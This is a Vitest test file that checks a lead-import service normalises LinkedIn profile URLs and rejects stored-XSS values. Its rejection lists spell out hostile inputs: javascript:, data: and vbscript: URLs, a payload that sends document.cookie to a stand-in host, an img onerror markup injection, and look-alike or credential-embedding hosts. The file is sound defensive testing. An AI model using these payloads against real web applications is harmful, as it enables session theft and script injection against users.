/**
 * Imported LinkedIn URLs are shown later as links in the web app, so a value like
 * `javascript:alert(1)//linkedin.com/in/x` must never be stored (stored XSS).
 */
import { beforeEach, describe, expect, it, vi } from "vitest";

const db = vi.hoisted(() => ({ query: vi.fn(), queryOne: vi.fn(), execute: vi.fn() }));
vi.mock("@plutomis/db", () => db);
vi.mock("node-appwrite", () => ({ Client: vi.fn(), Storage: vi.fn() }));
vi.mock("../services/lib/appwrite-sync.js", () => ({
    syncLeadSheetToAppwrite: vi.fn(),
    syncLeadsToAppwrite: vi.fn(),
}));

import { normalizeLinkedInProfileUrl, safeLinkedInUrl } from "../lib/linkedin-profile-url.js";
import { extractProfileIdFromUrl, importCsvLeads } from "../services/import-csv-leads.service.js";

describe("normalizeLinkedInProfileUrl", () => {
    it("builds a clean https://www.linkedin.com/in/<id> URL from a profile URL", () => {
        expect(normalizeLinkedInProfileUrl("https://www.linkedin.com/in/john-doe/?utm=1")).toEqual({ profileId: "john-doe", profileUrl: "https://www.linkedin.com/in/john-doe" });
        expect(normalizeLinkedInProfileUrl("http://linkedin.com/in/john-doe")).toEqual({ profileId: "john-doe", profileUrl: "https://www.linkedin.com/in/john-doe" });
        expect(normalizeLinkedInProfileUrl("  https://in.linkedin.com/in/john-doe#about  ")).toEqual({ profileId: "john-doe", profileUrl: "https://www.linkedin.com/in/john-doe" });
        expect(normalizeLinkedInProfileUrl("HTTPS://WWW.LINKEDIN.COM/in/John-Doe")).toEqual({ profileId: "John-Doe", profileUrl: "https://www.linkedin.com/in/John-Doe" });
    });

    it("accepts a URL that starts at the host, as exported files often have it", () => {
        expect(normalizeLinkedInProfileUrl("linkedin.com/in/jane")?.profileUrl).toBe("https://www.linkedin.com/in/jane");
        expect(normalizeLinkedInProfileUrl("www.linkedin.com/in/jane/")?.profileUrl).toBe("https://www.linkedin.com/in/jane");
    });

    it("keeps a non-ASCII slug as typed", () => {
        expect(normalizeLinkedInProfileUrl("https://www.linkedin.com/in/josé-garcía")?.profileId).toBe("josé-garcía");
        expect(normalizeLinkedInProfileUrl("https://www.linkedin.com/in/jos%C3%A9")?.profileId).toBe("jos%C3%A9");
    });

    it("keeps Sales Navigator lead URLs, rebuilt on www.linkedin.com", () => {
        expect(normalizeLinkedInProfileUrl("https://www.linkedin.com/sales/lead/ACwAAC6snfk,NAME_SEARCH,h2Q6?x=1")).toEqual({
            profileId: "ACwAAC6snfk",
            profileUrl: "https://www.linkedin.com/sales/lead/ACwAAC6snfk,NAME_SEARCH,h2Q6",
        });
    });

    it("rejects script and data URLs, even when they mention linkedin.com/in/", () => {
        for (const bad of [
            "javascript:alert(1)//linkedin.com/in/x",
            "JavaScript:alert(1)//https://www.linkedin.com/in/x",
            " javascript:fetch('//evil.example/'+document.cookie)//linkedin.com/in/x",
            "java\tscript:alert(1)//linkedin.com/in/x",
            "java\nscript:alert(1)//linkedin.com/in/x",
            "data:text/html,<script>alert(1)</script>//linkedin.com/in/x",
            "vbscript:msgbox(1)//linkedin.com/in/x",
            "VBScript:msgbox(1)//linkedin.com/in/x",
        ]) {
            expect(normalizeLinkedInProfileUrl(bad), bad).toBeNull();
            expect(extractProfileIdFromUrl(bad), bad).toBeNull();
            expect(safeLinkedInUrl(bad), bad).toBeNull();
        }
    });

    it("rejects hosts that only look like LinkedIn", () => {
        for (const bad of [
            "https://evil.example/in/john",
            "https://evil.example/?u=linkedin.com/in/john",
            "https://linkedin.com.evil.example/in/john",
            "https://notlinkedin.com/in/john",
            "https://www.linkedin.com@evil.example/in/john",
            "https://user:pw@www.linkedin.com/in/john",
            "https://evil.example\\@www.linkedin.com/in/john",
            "https://www.linkedin.com\\in\\john",
            "//www.linkedin.com/in/john",
            "ftp://www.linkedin.com/in/john",
        ]) {
            expect(normalizeLinkedInProfileUrl(bad), bad).toBeNull();
        }
    });

    it("rejects ids carrying markup and URLs with spaces or control characters", () => {
        expect(normalizeLinkedInProfileUrl('https://www.linkedin.com/in/x"><img src=x onerror=alert(1)>')).toBeNull();
        expect(normalizeLinkedInProfileUrl("https://www.linkedin.com/in/john doe")).toBeNull();
        expect(normalizeLinkedInProfileUrl("https://www.linkedin.com/in/john\u0000")).toBeNull();
    });

    it("rejects LinkedIn URLs that are not profiles, and empty values", () => {
        expect(normalizeLinkedInProfileUrl("https://www.linkedin.com/company/acme")).toBeNull();
        expect(normalizeLinkedInProfileUrl("https://www.linkedin.com/feed/?x=/in/john")).toBeNull();
        expect(normalizeLinkedInProfileUrl("")).toBeNull();
        expect(normalizeLinkedInProfileUrl(null)).toBeNull();
        expect(normalizeLinkedInProfileUrl(42)).toBeNull();
    });
});

describe("safeLinkedInUrl", () => {
    it("keeps any http(s) LinkedIn URL and drops everything else", () => {
        expect(safeLinkedInUrl("https://www.linkedin.com/sales/lead/ACw,NAME_SEARCH,x")).toBe("https://www.linkedin.com/sales/lead/ACw,NAME_SEARCH,x");
        expect(safeLinkedInUrl("https://www.linkedin.com/in/ACoAAB123")).toBe("https://www.linkedin.com/in/ACoAAB123");
        expect(safeLinkedInUrl("https://example.com/in/x")).toBeNull();
        expect(safeLinkedInUrl(undefined)).toBeNull();
    });
});

describe("importCsvLeads stores only the normalised URL", () => {
    beforeEach(() => {
        db.query.mockReset().mockResolvedValue([]);
        db.queryOne.mockReset().mockResolvedValue({ id: "sheet-1", workspace_id: "ws-1", lead_count: 0, campaign_id: null, linkedin_account_id: null });
        db.execute.mockReset().mockResolvedValue({});
    });

    it("rejects a javascript: row and stores a clean URL for a good one", async () => {
        const log = { info: vi.fn(), warn: vi.fn(), error: vi.fn() };
        const result = await importCsvLeads(null, {
            lead_sheet_id: "sheet-1",
            rows: [
                { profile_url: "javascript:alert(document.cookie)//linkedin.com/in/x", name: "Bad Row" },
                { profile_url: "linkedin.com/in/jane-doe/?trk=abc", name: "Jane Doe" },
            ],
        }, log);
        expect(result.created_count).toBe(1);
        expect(result.invalid_count).toBe(1);
        const inserts = db.execute.mock.calls.filter(([sql]) => String(sql).includes("INSERT INTO leads"));
        expect(inserts).toHaveLength(1);
        const params = inserts[0]![1] as unknown[];
        expect(params).toContain("https://www.linkedin.com/in/jane-doe");
        expect(params).toContain("jane-doe");
        expect(params.some((p) => typeof p === "string" && /javascript/i.test(p))).toBe(false);
    });
});
